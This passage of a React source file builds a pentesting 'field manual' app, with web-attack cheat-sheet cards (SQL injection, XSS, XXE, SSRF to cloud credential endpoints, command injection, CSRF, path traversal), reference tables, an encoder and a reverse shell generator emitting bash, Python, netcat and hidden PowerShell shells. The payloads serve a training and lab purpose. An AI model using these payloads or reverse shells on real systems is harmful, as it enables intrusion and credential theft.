      "Appended to a vulnerable parameter, this pads the injected UNION SELECT with NULLs to match the original query's column count, then pulls the DB version into the response. OWASP Top 10 A03: Injection.",
    tags: ["owasp", "sqli", "a03-injection"],
  },
  {
    id: "web-02",
    category: "websec",
    title: "Reflected XSS Probe",
    command: "<script>alert(document.domain)</script>",
    description:
      "A minimal payload that proves script execution in the victim's browser context. In a real assessment swap alert() for something that demonstrates impact, like exfiltrating document.cookie. OWASP A03: Injection.",
    tags: ["owasp", "xss", "a03-injection"],
  },
  {
    id: "web-03",
    category: "websec",
    title: "Local File Inclusion via PHP Wrapper",
    command: "php://filter/convert.base64-encode/resource=index.php",
    description:
      "Passed to a vulnerable 'include' or 'page' parameter, this abuses PHP's filter wrapper to read source files as base64 instead of executing them — a reliable way to read code the server would otherwise run. Related to OWASP A01/A05.",
    tags: ["owasp", "lfi", "path-traversal"],
  },
  {
    id: "web-04",
    category: "websec",
    title: "IDOR — Direct Object Reference",
    command: "GET /api/users/1001/invoice  ->  GET /api/users/1002/invoice",
    description:
      "If swapping the ID in the URL returns another user's data with no authorization check, that's an Insecure Direct Object Reference. OWASP Top 10 A01: Broken Access Control — often the highest-impact, easiest-to-find bug class.",
    tags: ["owasp", "idor", "a01-access-control"],
  },
  {
    id: "web-05",
    category: "websec",
    title: "SSRF — Cloud Metadata Endpoint",
    command: "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    description:
      "If an app fetches a user-supplied URL server-side, pointing it at the cloud metadata service can leak IAM credentials for the instance. OWASP Top 10 A10: Server-Side Request Forgery.",
    tags: ["owasp", "ssrf", "a10-ssrf", "cloud"],
  },
  {
    id: "web-06",
    category: "websec",
    title: "OS Command Injection",
    command: "127.0.0.1; cat /etc/passwd",
    description:
      "Appended to a field that gets passed to a shell command (like a 'ping' utility), the semicolon terminates the intended command and chains on an arbitrary one. OWASP Top 10 A03: Injection.",
    tags: ["owasp", "command-injection", "a03-injection"],
  },
  {
    id: "web-07",
    category: "websec",
    title: "XXE — XML External Entity",
    command:
      '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    description:
      "Defines a custom XML entity that points at a local file, then references it in the document body. If the parser resolves external entities, the file's contents get echoed back in the response. OWASP A05: Security Misconfiguration.",
    tags: ["owasp", "xxe", "a05-misconfig"],
  },
  {
    id: "web-08",
    category: "websec",
    title: "CSRF Auto-Submit PoC",
    command:
      '<form action="https://bank.example/transfer" method="POST">\n  <input name="amount" value="1000">\n  <input name="to" value="attacker">\n</form>\n<script>document.forms[0].submit()</script>',
    description:
      "A page that, just by being visited while the victim is logged into the target site, silently fires an authenticated state-changing request on their behalf. Defeated by CSRF tokens and SameSite cookies.",
    tags: ["owasp", "csrf", "a01-access-control"],
  },
  {
    id: "web-09",
    category: "websec",
    title: "Directory / Path Traversal",
    command: "GET /download?file=../../../../etc/passwd",
    description:
      "Walks out of the intended directory using '../' sequences to reach arbitrary files on the filesystem. Also worth trying URL-encoded ('%2e%2e%2f') and double-encoded variants when a naive filter blocks the raw form.",
    tags: ["owasp", "path-traversal", "a01-access-control"],
  },
  {
    id: "web-10",
    category: "websec",
    title: "Exposed .git Directory",
    command: "curl -s http://target.tld/.git/config",
    description:
      "Web servers that deploy straight from a repo checkout sometimes leave the .git folder publicly accessible. If so, tools like git-dumper can reconstruct the entire source tree, config files and all. OWASP A05: Security Misconfiguration.",
    tags: ["owasp", "a05-misconfig", "recon"],
  },
  {
    id: "web-11",
    category: "websec",
    title: "Open Redirect",
    command: "https://target.tld/login?next=https://evil-look-alike.tld",
    description:
      "If the 'next'/'redirect'/'url' parameter isn't validated against an allow-list, an attacker can craft a link on the trusted domain that bounces the victim to a phishing page — dangerous because the initial URL looks legitimate.",
    tags: ["owasp", "open-redirect", "a01-access-control"],
  },
  {
    id: "web-12",
    category: "websec",
    title: "Default / Weak Credentials Check",
    command: "admin:admin\nadmin:password\nroot:toor",
    description:
      "Before touching an exploit, always try the obvious default logins for whatever admin panel, router, or CMS you've found — OWASP A07: Identification and Authentication Failures. It works far more often than it should.",
    tags: ["owasp", "a07-auth-failures", "credentials"],
  },

  // ---------------- Acronyms & Certs ----------------
  {
    id: "acr-01",
    category: "acronyms",
    title: "CIA Triad",
    command: "C.I.A — Confidentiality, Integrity, Availability",
    description:
      "The foundational model for information security: keep data private (Confidentiality), unaltered and trustworthy (Integrity), and accessible when needed (Availability). Nearly every control maps back to one of these three goals.",
    tags: ["concept", "fundamentals"],
  },
  {
    id: "acr-02",
    category: "acronyms",
    title: "IOC",
    command: "IOC — Indicator of Compromise",
    description:
      "Forensic evidence that a breach may have occurred — a malicious file hash, a suspicious IP, an unexpected registry key. Blue teams collect IOCs to detect and hunt for related activity elsewhere in the environment.",
    tags: ["concept", "blue-team", "dfir"],
  },
  {
    id: "acr-03",
    category: "acronyms",
    title: "SIEM",
    command: "SIEM — Security Information and Event Management",
    description:
      "A platform (e.g. Splunk, Sentinel, Elastic) that aggregates logs from across an environment, correlates events, and raises alerts. The central nervous system of a SOC's detection capability.",
    tags: ["concept", "blue-team", "tooling"],
  },
  {
    id: "acr-04",
    category: "acronyms",
    title: "OSCP",
    command: "OSCP — Offensive Security Certified Professional",
    description:
      "A hands-on penetration testing certification from OffSec. Candidates compromise machines in a live exam lab and write a full professional report — widely respected because you cannot pass it by memorizing multiple-choice answers.",
    tags: ["cert", "offensive-security", "red-team"],
  },
  {
    id: "acr-05",
    category: "acronyms",
    title: "CISSP",
    command: "CISSP — Certified Information Systems Security Professional",
    description:
      "A broad, management-leaning certification from (ISC)² covering all 8 domains of the CBK — risk, architecture, identity, cryptography, and more. Requires 5 years of relevant experience; common target for senior/leadership security roles.",
    tags: ["cert", "grc", "management"],
  },
  {
    id: "acr-06",
    category: "acronyms",
    title: "Security+",
    command: "Security+ — CompTIA Security+",
    description:
      "A vendor-neutral, entry-level certification covering core security concepts: threats, cryptography basics, identity management, and risk. Often the first industry cert a student earns before specializing.",
    tags: ["cert", "entry-level", "fundamentals"],
  },
  {
    id: "acr-07",
    category: "acronyms",
    title: "CVE",
    command: "CVE — Common Vulnerabilities and Exposures",
    description:
      "A publicly cataloged, uniquely numbered identifier for a specific known vulnerability (e.g. CVE-2021-44228 for Log4Shell). The shared vocabulary that lets vendors, researchers, and scanners all refer to the exact same bug.",
    tags: ["concept", "vulnerability-management"],
  },
  {
    id: "acr-08",
    category: "acronyms",
    title: "CVSS",
    command: "CVSS — Common Vulnerability Scoring System",
    description:
      "A standardized 0-10 severity score for a vulnerability, based on factors like attack complexity, privileges required, and impact. Used to triage which CVEs to patch first when you can't fix everything at once.",
    tags: ["concept", "vulnerability-management"],
  },
  {
    id: "acr-09",
    category: "acronyms",
    title: "APT",
    command: "APT — Advanced Persistent Threat",
    description:
      "A well-resourced adversary (often nation-state linked) that gains a long-term, stealthy foothold in a target network rather than a smash-and-grab attack. Named APT groups are tracked and numbered by threat-intel vendors.",
    tags: ["concept", "threat-intel"],
  },
  {
    id: "acr-10",
    category: "acronyms",
    title: "TTP",
    command: "TTP — Tactics, Techniques, and Procedures",
    description:
      "Describes an adversary's behavior at three levels of detail: the high-level goal (Tactic), how it's achieved (Technique), and the specific implementation (Procedure). The organizing structure behind frameworks like MITRE ATT&CK.",
    tags: ["concept", "threat-intel"],
  },
  {
    id: "acr-11",
    category: "acronyms",
    title: "MITRE ATT&CK",
    command: "ATT&CK — Adversarial Tactics, Techniques, and Common Knowledge",
    description:
      "A free, community-curated knowledge base that maps real-world adversary behavior into a matrix of tactics and techniques. Used to plan red-team engagements, build detections, and score defensive coverage.",
    tags: ["concept", "framework", "red-team", "blue-team"],
  },
  {
    id: "acr-12",
    category: "acronyms",
    title: "PTES",
    command: "PTES — Penetration Testing Execution Standard",
    description:
      "A methodology that defines seven phases of a professional pentest, from pre-engagement and intelligence gathering through exploitation and reporting. A common structural reference when scoping or writing up an assessment.",
    tags: ["concept", "methodology", "red-team"],
  },
  {
    id: "acr-13",
    category: "acronyms",
    title: "CEH",
    command: "CEH — Certified Ethical Hacker",
    description:
      "An EC-Council certification covering broad offensive-security theory and tooling, largely via multiple-choice exam. Widely recognized as an HR checkbox, though generally seen as less hands-on than OSCP.",
    tags: ["cert", "offensive-security"],
  },
  {
    id: "acr-14",
    category: "acronyms",
    title: "eJPT",
    command: "eJPT — eLearnSecurity Junior Penetration Tester",
    description:
      "An affordable, fully practical entry-level pentesting certification from INE. A common recommended first hands-on cert for students before attempting something like OSCP.",
    tags: ["cert", "entry-level", "offensive-security"],
  },
];

/* ------------------------------------------------------------------ */
/*  CIDR reference data                                                 */
/* ------------------------------------------------------------------ */

interface CidrRow {
  cidr: string;
  mask: string;
  total: number;
  usable: number;
}

const CIDR_TABLE: CidrRow[] = [
  { cidr: "/32", mask: "255.255.255.255", total: 1, usable: 1 },
  { cidr: "/31", mask: "255.255.255.254", total: 2, usable: 2 },
  { cidr: "/30", mask: "255.255.255.252", total: 4, usable: 2 },
  { cidr: "/29", mask: "255.255.255.248", total: 8, usable: 6 },
  { cidr: "/28", mask: "255.255.255.240", total: 16, usable: 14 },
  { cidr: "/27", mask: "255.255.255.224", total: 32, usable: 30 },
  { cidr: "/26", mask: "255.255.255.192", total: 64, usable: 62 },
  { cidr: "/25", mask: "255.255.255.128", total: 128, usable: 126 },
  { cidr: "/24", mask: "255.255.255.0", total: 256, usable: 254 },
  { cidr: "/23", mask: "255.255.254.0", total: 512, usable: 510 },
  { cidr: "/22", mask: "255.255.252.0", total: 1024, usable: 1022 },
  { cidr: "/21", mask: "255.255.248.0", total: 2048, usable: 2046 },
  { cidr: "/20", mask: "255.255.240.0", total: 4096, usable: 4094 },
  { cidr: "/19", mask: "255.255.224.0", total: 8192, usable: 8190 },
  { cidr: "/18", mask: "255.255.192.0", total: 16384, usable: 16382 },
  { cidr: "/17", mask: "255.255.128.0", total: 32768, usable: 32766 },
  { cidr: "/16", mask: "255.255.0.0", total: 65536, usable: 65534 },
  { cidr: "/15", mask: "255.254.0.0", total: 131072, usable: 131070 },
  { cidr: "/14", mask: "255.252.0.0", total: 262144, usable: 262142 },
  { cidr: "/13", mask: "255.248.0.0", total: 524288, usable: 524286 },
  { cidr: "/12", mask: "255.240.0.0", total: 1048576, usable: 1048574 },
  { cidr: "/11", mask: "255.224.0.0", total: 2097152, usable: 2097150 },
  { cidr: "/10", mask: "255.192.0.0", total: 4194304, usable: 4194302 },
  { cidr: "/9", mask: "255.128.0.0", total: 8388608, usable: 8388606 },
  { cidr: "/8", mask: "255.0.0.0", total: 16777216, usable: 16777214 },
];

const RFC1918_BLOCKS = [
  { block: "10.0.0.0/8", range: "10.0.0.0 – 10.255.255.255", class: "Class A" },
  { block: "172.16.0.0/12", range: "172.16.0.0 – 172.31.255.255", class: "Class B" },
  { block: "192.168.0.0/16", range: "192.168.0.0 – 192.168.255.255", class: "Class C" },
];

/* ------------------------------------------------------------------ */
/*  Category metadata & accent tokens (kept as literal strings so       */
/*  Tailwind's scanner can find them)                                   */
/* ------------------------------------------------------------------ */

const CATEGORY_META: Record<
  TabId,
  { label: string; short: string; icon: LucideIcon }
> = {
  all: { label: "All", short: "All", icon: LayoutGrid },
  cli: { label: "Linux & Windows CLI", short: "CLI", icon: SquareTerminal },
  nmap: { label: "Nmap & Scanning", short: "Nmap", icon: ScanSearch },
  ports: { label: "Ports & Protocols", short: "Ports", icon: Plug },
  shell: { label: "Reverse Shell Generator", short: "Rev Shell", icon: Zap },
  websec: { label: "Web Sec & OWASP", short: "Web Sec", icon: ShieldAlert },
  cidr: { label: "CIDR & Networking", short: "CIDR", icon: Network },
  acronyms: { label: "Acronyms & Certs", short: "Acronyms", icon: GraduationCap },
};

const TAB_ORDER: TabId[] = [
  "all",
  "cli",
  "nmap",
  "ports",
  "shell",
  "websec",
  "cidr",
  "acronyms",
];

const ACCENT: Record<
  CardCategory,
  { text: string; border: string; bg: string; dot: string; hoverBorder: string }
> = {
  cli: {
    text: "text-sky-400",
    border: "border-sky-500/30",
    bg: "bg-sky-500/10",
    dot: "bg-sky-400",
    hoverBorder: "hover:border-sky-500/40",
  },
  nmap: {
    text: "text-emerald-400",
    border: "border-emerald-500/30",
    bg: "bg-emerald-500/10",
    dot: "bg-emerald-400",
    hoverBorder: "hover:border-emerald-500/40",
  },
  ports: {
    text: "text-violet-400",
    border: "border-violet-500/30",
    bg: "bg-violet-500/10",
    dot: "bg-violet-400",
    hoverBorder: "hover:border-violet-500/40",
  },
  websec: {
    text: "text-rose-400",
    border: "border-rose-500/30",
    bg: "bg-rose-500/10",
    dot: "bg-rose-400",
    hoverBorder: "hover:border-rose-500/40",
  },
  acronyms: {
    text: "text-fuchsia-400",
    border: "border-fuchsia-500/30",
    bg: "bg-fuchsia-500/10",
    dot: "bg-fuchsia-400",
    hoverBorder: "hover:border-fuchsia-500/40",
  },
};

/* ------------------------------------------------------------------ */
/*  Small shared UI primitives                                          */
/* ------------------------------------------------------------------ */

function useClipboard() {
  const [copiedId, setCopiedId] = useState<string | null>(null);
  const timeoutRef = useRef<ReturnType<typeof setTimeout> | null>(null);

  const copy = useCallback(async (id: string, text: string) => {
    try {
      if (navigator.clipboard && window.isSecureContext) {
        await navigator.clipboard.writeText(text);
      } else {
        const ta = document.createElement("textarea");
        ta.value = text;
        ta.style.position = "fixed";
        ta.style.opacity = "0";
        document.body.appendChild(ta);
        ta.focus();
        ta.select();
        document.execCommand("copy");
        document.body.removeChild(ta);
      }
      setCopiedId(id);
      if (timeoutRef.current) clearTimeout(timeoutRef.current);
      timeoutRef.current = setTimeout(() => setCopiedId(null), 1600);
    } catch (err) {
      console.error("Clipboard write failed", err);
    }
  }, []);

  return { copiedId, copy };
}

function CopyButton({
  id,
  text,
  copiedId,
  onCopy,
  small = false,
}: {
  id: string;
  text: string;
  copiedId: string | null;
  onCopy: (id: string, text: string) => void;
  small?: boolean;
}) {
  const copied = copiedId === id;
  return (
    <button
      type="button"
      onClick={() => onCopy(id, text)}
      className={[
        "inline-flex items-center gap-1.5 rounded-md border font-medium transition-all duration-150",
        small ? "px-2 py-1 text-[11px]" : "px-2.5 py-1.5 text-xs",
        copied
          ? "border-emerald-500/50 bg-emerald-500/15 text-emerald-300"
          : "border-zinc-700 bg-zinc-900 text-zinc-400 hover:border-emerald-500/40 hover:text-emerald-300",
      ].join(" ")}
    >
      {copied ? (
        <>
          <Check className="h-3.5 w-3.5" />
          Copied!
        </>
      ) : (
        <>
          <Copy className="h-3.5 w-3.5" />
          Copy
        </>
      )}
    </button>
  );
}

function Tag({ children }: { children: ReactNode }) {
  return (
    <span className="rounded-full border border-zinc-800 bg-zinc-900/80 px-2 py-0.5 text-[10px] uppercase tracking-wide text-zinc-500">
      {children}
    </span>
  );
}

function CategoryBadge({ category }: { category: CardCategory }) {
  const accent = ACCENT[category];
  const meta = CATEGORY_META[category];
  return (
    <span
      className={[
        "inline-flex items-center gap-1.5 rounded-md border px-2 py-1 text-[11px] font-semibold uppercase tracking-wide",
        accent.border,
        accent.bg,
        accent.text,
      ].join(" ")}
    >
      <span className={`h-1.5 w-1.5 rounded-full ${accent.dot}`} />
      {meta.short}
    </span>
  );
}

/* ------------------------------------------------------------------ */
/*  Cheat sheet card                                                    */
/* ------------------------------------------------------------------ */

function EntryCard({
  entry,
  copiedId,
  onCopy,
}: {
  entry: CheatEntry;
  copiedId: string | null;
  onCopy: (id: string, text: string) => void;
}) {
  const accent = ACCENT[entry.category];
  return (
    <div
      className={[
        "animate-fade-in-up group flex flex-col gap-3 rounded-lg border border-zinc-800 bg-zinc-900/50 p-4 transition-colors",
        accent.hoverBorder,
      ].join(" ")}
    >
      <div className="flex flex-wrap items-start justify-between gap-2">
        <div className="flex flex-col gap-1.5">
          <h3 className="text-sm font-semibold text-zinc-100">
            {entry.title}
          </h3>
          <div className="flex flex-wrap items-center gap-1.5">
            <CategoryBadge category={entry.category} />
            {entry.os && (
              <span className="rounded-md border border-zinc-800 bg-zinc-950 px-2 py-1 text-[10px] font-medium uppercase tracking-wide text-zinc-500">
                {entry.os}
              </span>
            )}
          </div>
        </div>
      </div>

      <div className="relative overflow-hidden rounded-md border border-zinc-800 bg-black/60">
        <div className="flex items-center justify-between border-b border-zinc-800 bg-zinc-950/80 px-3 py-1.5">
          <div className="flex gap-1.5">
            <span className="h-2 w-2 rounded-full bg-zinc-700" />
            <span className="h-2 w-2 rounded-full bg-zinc-700" />
            <span className="h-2 w-2 rounded-full bg-zinc-700" />
          </div>
          <CopyButton
            id={entry.id}
            text={entry.command}
            copiedId={copiedId}
            onCopy={onCopy}
            small
          />
        </div>
        <pre className="overflow-x-auto px-3 py-2.5 text-[12.5px] leading-relaxed text-emerald-300">
          <code>{entry.command}</code>
        </pre>
      </div>

      <p className="text-[13px] leading-relaxed text-zinc-400">
        {entry.description}
      </p>

      <div className="mt-auto flex flex-wrap gap-1.5 pt-1">
        {entry.tags.map((tag) => (
          <Tag key={tag}>{tag}</Tag>
        ))}
      </div>
    </div>
  );
}

/* ------------------------------------------------------------------ */
/*  Reverse Shell Generator                                             */
/* ------------------------------------------------------------------ */

function buildShells(lhost: string, lport: string) {
  const host = lhost.trim() || "10.10.10.10";
  const port = lport.trim() || "4444";

  return {
    bash: `bash -i >& /dev/tcp/${host}/${port} 0>&1`,
    python3: `python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${host}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/bash")'`,
    netcat: `rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${host} ${port} >/tmp/f`,
    powershell: `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$c=New-Object Net.Sockets.TCPClient('${host}',${port});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sby=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sby,0,$sby.Length);$s.Flush()};$c.Close()"`,
  };
}

const SHELL_LABELS: { key: keyof ReturnType<typeof buildShells>; label: string }[] = [
  { key: "bash", label: "Bash" },
  { key: "python3", label: "Python3" },
  { key: "netcat", label: "Netcat" },
  { key: "powershell", label: "PowerShell" },
];

function ReverseShellGenerator({
  copiedId,
  onCopy,
}: {
  copiedId: string | null;
  onCopy: (id: string, text: string) => void;
}) {
  const [lhost, setLhost] = useState("10.10.10.10");
  const [lport, setLport] = useState("4444");

  const shells = useMemo(() => buildShells(lhost, lport), [lhost, lport]);

  return (
    <div className="flex flex-col gap-5">
      <div className="flex items-start gap-3 rounded-lg border border-amber-500/30 bg-amber-500/5 p-3 text-[13px] text-amber-200/90">
        <AlertTriangle className="mt-0.5 h-4 w-4 shrink-0 text-amber-400" />
        <p>
          For use against systems you own or are explicitly authorized to
          test — labs, CTFs, and scoped engagements only.
        </p>
      </div>

      <div className="grid gap-4 sm:grid-cols-2">
        <label className="flex flex-col gap-1.5">
          <span className="text-xs font-semibold uppercase tracking-wide text-zinc-500">
            LHOST
          </span>
          <input
            value={lhost}
            onChange={(e) => setLhost(e.target.value)}
            placeholder="10.10.10.10"
            spellCheck={false}
            className="rounded-md border border-zinc-800 bg-zinc-950 px-3 py-2 text-sm text-emerald-300 outline-none placeholder:text-zinc-600 focus:border-emerald-500/50 focus:ring-1 focus:ring-emerald-500/30"
          />
        </label>
        <label className="flex flex-col gap-1.5">
          <span className="text-xs font-semibold uppercase tracking-wide text-zinc-500">
            LPORT
          </span>
          <input
            value={lport}
            onChange={(e) => setLport(e.target.value)}
            placeholder="4444"
            spellCheck={false}
            className="rounded-md border border-zinc-800 bg-zinc-950 px-3 py-2 text-sm text-emerald-300 outline-none placeholder:text-zinc-600 focus:border-emerald-500/50 focus:ring-1 focus:ring-emerald-500/30"
          />
        </label>
      </div>

      <div className="grid gap-4">
        {SHELL_LABELS.map(({ key, label }) => (
          <div
            key={key}
            className="overflow-hidden rounded-lg border border-zinc-800 bg-zinc-900/50"
          >
            <div className="flex items-center justify-between border-b border-zinc-800 bg-zinc-950/70 px-3 py-2">
              <span className="text-xs font-semibold uppercase tracking-wide text-zinc-400">
                {label}
              </span>
              <CopyButton
                id={`shell-${key}`}
                text={shells[key]}
                copiedId={copiedId}
                onCopy={onCopy}
                small
              />
            </div>
            <pre className="overflow-x-auto px-3 py-2.5 text-[12.5px] leading-relaxed text-emerald-300">
              <code>{shells[key]}</code>
            </pre>
          </div>
        ))}
      </div>

      <p className="text-xs leading-relaxed text-zinc-500">
        Listener reminder: start{" "}
        <code className="rounded bg-zinc-900 px-1.5 py-0.5 text-emerald-400">
          nc -lvnp {lport.trim() || "4444"}
        </code>{" "}
        on your attack box before triggering any of the payloads above.
      </p>
    </div>
  );
}

/* ------------------------------------------------------------------ */
/*  CIDR reference table                                                */
/* ------------------------------------------------------------------ */

function CidrReferenceTable() {
  return (
    <div className="flex flex-col gap-5">
      <div className="overflow-hidden rounded-lg border border-zinc-800">
        <div className="overflow-x-auto">
          <table className="w-full min-w-[520px] border-collapse text-left text-[13px]">
            <thead>
              <tr className="border-b border-zinc-800 bg-zinc-900/80 text-[11px] uppercase tracking-wide text-zinc-500">
                <th className="px-3 py-2 font-semibold">CIDR</th>
                <th className="px-3 py-2 font-semibold">Subnet Mask</th>
                <th className="px-3 py-2 font-semibold">Total IPs</th>
                <th className="px-3 py-2 font-semibold">Usable IPs</th>
              </tr>
            </thead>
            <tbody>
              {CIDR_TABLE.map((row, i) => (
                <tr
                  key={row.cidr}
                  className={[
                    "border-b border-zinc-900",
                    i % 2 === 0 ? "bg-transparent" : "bg-zinc-900/30",
                  ].join(" ")}
                >
                  <td className="px-3 py-2 font-semibold text-cyan-400">
                    {row.cidr}
                  </td>
                  <td className="px-3 py-2 text-zinc-300">{row.mask}</td>
                  <td className="px-3 py-2 text-zinc-400">
                    {row.total.toLocaleString()}
                  </td>
                  <td className="px-3 py-2 text-zinc-400">
                    {row.usable.toLocaleString()}
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      </div>

      <div>
        <h3 className="mb-2 text-xs font-semibold uppercase tracking-wide text-zinc-500">
          RFC 1918 — Private IP Blocks
        </h3>
        <div className="grid gap-3 sm:grid-cols-3">
          {RFC1918_BLOCKS.map((b) => (
            <div
              key={b.block}
              className="rounded-lg border border-zinc-800 bg-zinc-900/50 p-3"
            >
              <p className="text-sm font-semibold text-cyan-400">
                {b.block}
              </p>
              <p className="mt-1 text-[12px] text-zinc-400">{b.range}</p>
              <p className="mt-2 text-[10px] uppercase tracking-wide text-zinc-600">
                {b.class}
              </p>
            </div>
          ))}
        </div>
      </div>
    </div>
  );
}

/* ------------------------------------------------------------------ */
/*  Hash & Encoder Playground                                           */
/* ------------------------------------------------------------------ */

function safeBtoa(input: string): string {
  try {
    return btoa(unescape(encodeURIComponent(input)));
  } catch {
    return "";
  }
}

function safeAtob(input: string): string | null {
  try {
    return decodeURIComponent(escape(atob(input)));
  } catch {
    return null;
  }
}

function safeDecodeURI(input: string): string | null {
  try {
    return decodeURIComponent(input);
  } catch {
    return null;
  }
}

async function sha256Hex(input: string): Promise<string> {
  const enc = new TextEncoder().encode(input);
  const digest = await crypto.subtle.digest("SHA-256", enc);
  return Array.from(new Uint8Array(digest))
    .map((b) => b.toString(16).padStart(2, "0"))
    .join("");
}

function ResultField({
  id,
  label,
  value,
  copiedId,
  onCopy,
}: {
  id: string;
  label: string;
  value: string;
  copiedId: string | null;
  onCopy: (id: string, text: string) => void;
}) {
  return (
    <div className="rounded-md border border-zinc-800 bg-zinc-950">
      <div className="flex items-center justify-between border-b border-zinc-800 px-3 py-1.5">
        <span className="text-[11px] font-semibold uppercase tracking-wide text-zinc-500">
          {label}
        </span>
        <CopyButton id={id} text={value} copiedId={copiedId} onCopy={onCopy} small />
      </div>
      <p className="break-all px-3 py-2 text-[12.5px] leading-relaxed text-emerald-300">
        {value || <span className="text-zinc-600">—</span>}
      </p>
    </div>
  );
}

function HashEncoderPlayground({
  copiedId,
  onCopy,
}: {
  copiedId: string | null;
  onCopy: (id: string, text: string) => void;
}) {
  const [input, setInput] = useState("Cybersec Field Manual");
  const [sha256, setSha256] = useState("");

  useEffect(() => {
    let cancelled = false;
    sha256Hex(input)
      .then((hex) => {
        if (!cancelled) setSha256(hex);
      })
      .catch(() => {
        if (!cancelled) setSha256("");
      });
    return () => {
      cancelled = true;
    };
  }, [input]);

  const sha256Display = input ? sha256 : "";

  const base64Encoded = useMemo(() => safeBtoa(input), [input]);
  const base64Decoded = useMemo(() => safeAtob(input), [input]);
  const urlEncoded = useMemo(() => encodeURIComponent(input), [input]);
  const urlDecoded = useMemo(() => safeDecodeURI(input), [input]);

  return (
    <div className="flex flex-col gap-5">
      <label className="flex flex-col gap-1.5">
        <span className="flex items-center gap-1.5 text-xs font-semibold uppercase tracking-wide text-zinc-500">
          <Binary className="h-3.5 w-3.5" /> Input
        </span>
        <textarea
          value={input}
          onChange={(e) => setInput(e.target.value)}
          rows={2}
          spellCheck={false}
          placeholder="Type or paste text to encode, decode, or hash…"
          className="resize-y rounded-md border border-zinc-800 bg-zinc-950 px-3 py-2 text-sm text-zinc-100 outline-none placeholder:text-zinc-600 focus:border-emerald-500/50 focus:ring-1 focus:ring-emerald-500/30"
        />
      </label>

      <div className="grid gap-3 sm:grid-cols-2">
        <ResultField
          id="enc-b64-encode"
          label="Base64 Encode"
          value={base64Encoded}
          copiedId={copiedId}
          onCopy={onCopy}
        />
        <ResultField
          id="enc-b64-decode"
          label="Base64 Decode"
          value={base64Decoded ?? "Invalid Base64 input"}
          copiedId={copiedId}
          onCopy={onCopy}
        />
        <ResultField
          id="enc-url-encode"
          label="URL Encode"
          value={urlEncoded}
          copiedId={copiedId}
          onCopy={onCopy}
        />
        <ResultField
          id="enc-url-decode"
          label="URL Decode"
          value={urlDecoded ?? "Invalid URL-encoded input"}
          copiedId={copiedId}
          onCopy={onCopy}
        />
      </div>

      <div className="flex items-center gap-1.5 text-xs font-semibold uppercase tracking-wide text-zinc-500">
        <HashIcon className="h-3.5 w-3.5" /> SHA-256
      </div>
      <ResultField
        id="enc-sha256"
        label="Digest (hex)"
        value={sha256Display}
        copiedId={copiedId}
        onCopy={onCopy}
      />
    </div>
  );
}

/* ------------------------------------------------------------------ */
/*  Boot sequence overlay (signature terminal-boot micro-interaction)   */
/* ------------------------------------------------------------------ */

const BOOT_LINES = [
  "[ OK ] Mounting cheat-sheet database…",
  "[ OK ] Loading nmap script library…",
  "[ OK ] Compiling payload templates…",
  "[ OK ] Field manual ready.",
];

function BootOverlay({ onDone }: { onDone: () => void }) {
  useEffect(() => {
    const t = setTimeout(onDone, 1300);
    return () => clearTimeout(t);
  }, [onDone]);

  return (
    <div
      onClick={onDone}
      className="fixed inset-0 z-50 flex cursor-pointer items-center justify-center bg-zinc-950"
    >
      <div className="w-[min(420px,90vw)] font-mono text-[13px] text-emerald-400">
        {BOOT_LINES.map((line, i) => (
          <p
            key={line}
            className="animate-fade-in-up opacity-0"
            style={{
              animationDelay: `${i * 220}ms`,
              animationFillMode: "forwards",
            }}
          >
            {line}
          </p>
        ))}
        <p className="mt-2 text-zinc-600">
          press any key or click to skip
          <span className="cursor-blink text-emerald-500">_</span>
        </p>
      </div>
    </div>
  );
}

/* ------------------------------------------------------------------ */
/*  Main component                                                      */
/* ------------------------------------------------------------------ */

export default function CybersecFieldManual() {
  const [booted, setBooted] = useState(false);
  const [activeTab, setActiveTab] = useState<TabId>("all");
  const [query, setQuery] = useState("");
  const [mobileNavOpen, setMobileNavOpen] = useState(false);
  const searchRef = useRef<HTMLInputElement | null>(null);
  const { copiedId, copy } = useClipboard();

  // "/" focuses the search bar, unless the user is already typing somewhere.
  useEffect(() => {
    function handleKeydown(e: KeyboardEvent) {
      if (!booted) {
        setBooted(true);
        return;
      }
      const target = e.target as HTMLElement | null;
      const isTyping =
        target &&
        (target.tagName === "INPUT" ||
          target.tagName === "TEXTAREA" ||
          target.isContentEditable);
      if (e.key === "/" && !isTyping) {
        e.preventDefault();
        searchRef.current?.focus();
      }
      if (e.key === "Escape") {
        searchRef.current?.blur();
      }
    }
    window.addEventListener("keydown", handleKeydown);
    return () => window.removeEventListener("keydown", handleKeydown);
  }, [booted]);

  const normalizedQuery = query.trim().toLowerCase();

  const searchResults = useMemo(() => {
    if (!normalizedQuery) return [];
    return CHEAT_SHEET_DATA.filter((entry) => {
      const haystack = [
        entry.title,
        entry.command,
        entry.description,
        entry.category,
        entry.os ?? "",
        ...entry.tags,
      ]
        .join(" ")
        .toLowerCase();
      return haystack.includes(normalizedQuery);
    });
  }, [normalizedQuery]);

  const entriesForTab = useMemo(() => {
    if (activeTab === "all" || activeTab === "shell" || activeTab === "cidr") {
      return CHEAT_SHEET_DATA;
    }
    return CHEAT_SHEET_DATA.filter((e) => e.category === activeTab);
  }, [activeTab]);

  const isSearching = normalizedQuery.length > 0;

  function selectTab(tab: TabId) {
    setActiveTab(tab);
    setMobileNavOpen(false);
  }

  return (
    <div className="mx-auto flex min-h-screen max-w-[1400px] flex-col">
      {!booted && <BootOverlay onDone={() => setBooted(true)} />}

      {/* -------------------------- Header -------------------------- */}
      <header className="sticky top-0 z-40 border-b border-zinc-800 bg-zinc-950/90 backdrop-blur">
        <div className="flex items-center gap-3 px-4 py-3 sm:px-6">
          <button
            type="button"
            onClick={() => setMobileNavOpen((v) => !v)}
